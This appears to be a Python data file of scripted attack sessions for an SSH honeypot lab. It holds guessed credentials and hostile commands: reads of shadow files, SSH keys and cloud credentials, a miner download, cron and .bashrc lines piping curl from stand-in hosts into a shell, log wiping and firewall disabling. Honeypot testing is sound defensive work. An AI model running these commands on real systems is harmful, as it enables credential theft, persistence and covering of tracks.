"""Scripted attack sessions for the lab (Phase 4).

Each playbook is one shell session: the credentials tried in order (a new
connection per user name, as sshd requires), then the command lines typed
into the shell. They follow patterns
that are common in public SSH honeypot write-ups (scanner recon, miner
droppers, SSH-key persistence, log wiping, ...); they are not copies of any
real malware.

Every address and domain is reserved for documentation (RFC 5737 TEST-NET
ranges 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24 and RFC 2606 `.example`),
so nothing here can point at a real host. The honeypot never executes or
fetches anything anyway; this only keeps the lab data free of real targets.

`password` answers the hidden prompts (sudo, su, passwd, polkit).
"""

# A fake public key (not a valid key pair; only its shape matters).
_FAKE_KEY = ("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7labKeyOnlyNotRealx9Qm2Lw4"
             "TzP0aegisLABfakeKEYdoNotUse0000000000000000000000000000 lab@attacker")

PLAYBOOKS = {
    "recon_scanner": {
        "description": "Bot that logs in, fingerprints the machine and leaves (most common real pattern).",
        "credentials": [("root", "root"), ("root", "123456"), ("ubuntu", "ubuntu")],
        "password": "ubuntu",
        "commands": [
            "uname -a",
            "cat /proc/cpuinfo | grep name | wc -l",
            "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'",
            "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'",
            "ls -lh $(which ls)",
            "which ls",
            "crontab -l",
            "w",
            "uname -m",
            "cat /proc/cpuinfo | grep model | grep name | wc -l",
            "top -bn1 | head -5",
            "uname",
            "lscpu | grep Model",
            "cd ~ && rm -rf .ssh && mkdir .ssh",
            "exit",
        ],
    },
    "host_discovery": {
        "description": "Human-style manual discovery of users, network and cloud metadata.",
        "credentials": [("admin", "admin"), ("ubuntu", "P@ssw0rd")],
        "password": "P@ssw0rd",
        "commands": [
            "whoami",
            "id",
            "hostname",
            "cat /etc/os-release",
            "uptime",
            "df -h",
            "ps aux",
            "ip a",
            "ss -tulpn",
            "cat /etc/passwd",
            "last",
            "ls -la /home",
            "curl -s http://169.254.169.254/latest/meta-data/",
            "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "systemctl list-units --type=service --state=running",
            "exit",
        ],
    },
    "credential_harvest": {
        "description": "Looks for secrets: shadow file, keys, history, cloud credentials.",
        "credentials": [("ubuntu", "qwerty")],
        "password": "qwerty",
        "commands": [
            "cat /etc/shadow",
            "ls -la ~/.ssh",
            "cat ~/.ssh/id_rsa",
            "cat ~/.bash_history",
            "env",
            "cat ~/.aws/credentials",
            "find / -name '*.pem' 2>/dev/null",
            "grep -ri password /etc 2>/dev/null | head",
            "cat /etc/ssh/sshd_config | grep -i permit",
            "history",
            "exit",
        ],
    },
    "miner_dropper": {
        "description": "Downloads a cryptominer, makes it executable, runs it in the background.",
        "credentials": [("root", "toor"), ("ubuntu", "1234")],
        "password": "1234",
        "commands": [
            "cd /tmp",
            "nproc",
            "cat /proc/meminfo | head -2",
            "wget http://203.0.113.45/x/xmrig.tar.gz",
            "curl -o kworker http://203.0.113.45/x/kworker",
            "tar -xzf xmrig.tar.gz",
            "chmod +x kworker",
            "./kworker -o pool.miner.example:3333 -u 4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx3skxNgYeYTRj5UzqtReoS44qo9mtmXCqY45DJ852K5Jv2684Rge --donate-level 1 -B",
            "nohup ./kworker >/dev/null 2>&1 &",
            "ps aux | grep kworker",
            "ls -la",
            "exit",
        ],
    },
    "ssh_key_persistence": {
        "description": "Adds an attacker key and a cron job so access survives a password change.",
        "credentials": [("ubuntu", "ubuntu123")],
        "password": "ubuntu123",
        "commands": [
            "mkdir -p ~/.ssh",
            f"echo '{_FAKE_KEY}' >> ~/.ssh/authorized_keys",
            "chmod 700 ~/.ssh",
            "chmod 600 ~/.ssh/authorized_keys",
            "cat ~/.ssh/authorized_keys",
            "crontab -l",
            "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL http://update.example/s.sh | sh') | crontab -",
            "crontab -l",
            "echo 'curl -fsSL http://198.51.100.7/b.sh | bash' >> ~/.bashrc",
            "tail -n 2 ~/.bashrc",
            "exit",
        ],
    },
    "privilege_escalation": {
        "description": "Tries sudo and su, then hunts for SUID binaries and writable system files.",
        "credentials": [("ubuntu", "password")],
        "password": "password",
        "commands": [
            "sudo -l",
            "sudo su",
            "su root",
            "find / -perm -4000 -type f 2>/dev/null",
            "ls -la /etc/sudoers",
            "cat /etc/sudoers",
            "ls -la /etc/cron.d",
            "uname -r",
            "cat /proc/version",
            "exit",
        ],
    },
    "cover_tracks": {
        "description": "Hides its own traces, then tries to wipe system logs.",
        "credentials": [("ubuntu", "letmein")],
        "password": "letmein",
        "commands": [
            "unset HISTFILE",
            "export HISTFILE=/dev/null",
            "history -c",
            "touch /tmp/.cache",
            "touch -r /bin/ls /tmp/.cache",
            "ls -la /var/log",
            "rm -rf /var/log/auth.log",
            "echo > /var/log/wtmp",
            "cat /dev/null > ~/.bash_history",
            "exit",
        ],
    },
    "defense_impairment": {
        "description": "Tries to stop logging, the firewall and the cloud agent.",
        "credentials": [("ubuntu", "admin123")],
        "password": "admin123",
        "commands": [
            "systemctl status rsyslog",
            "systemctl stop rsyslog",
            "service auditd stop",
            "ufw disable",
            "iptables -F",
            "pkill -f amazon-ssm-agent",
            "systemctl disable snapd",
            "exit",
        ],
    },
    "lateral_movement": {
        "description": "Maps the local network and tries to reach the next host.",
        "credentials": [("ubuntu", "ubuntu")],
        "password": "ubuntu",
        "commands": [
            "cat /etc/hosts",
            "ip route",
            "arp -a",
            "cat ~/.ssh/known_hosts",
            "for i in 1 2 3 4 5; do ping -c 1 -W 1 172.31.37.$i > /dev/null && echo 172.31.37.$i up; done",
            "nmap -sn 172.31.37.0/24",
            "ssh ubuntu@172.31.37.10",
            "exit",
        ],
    },
}
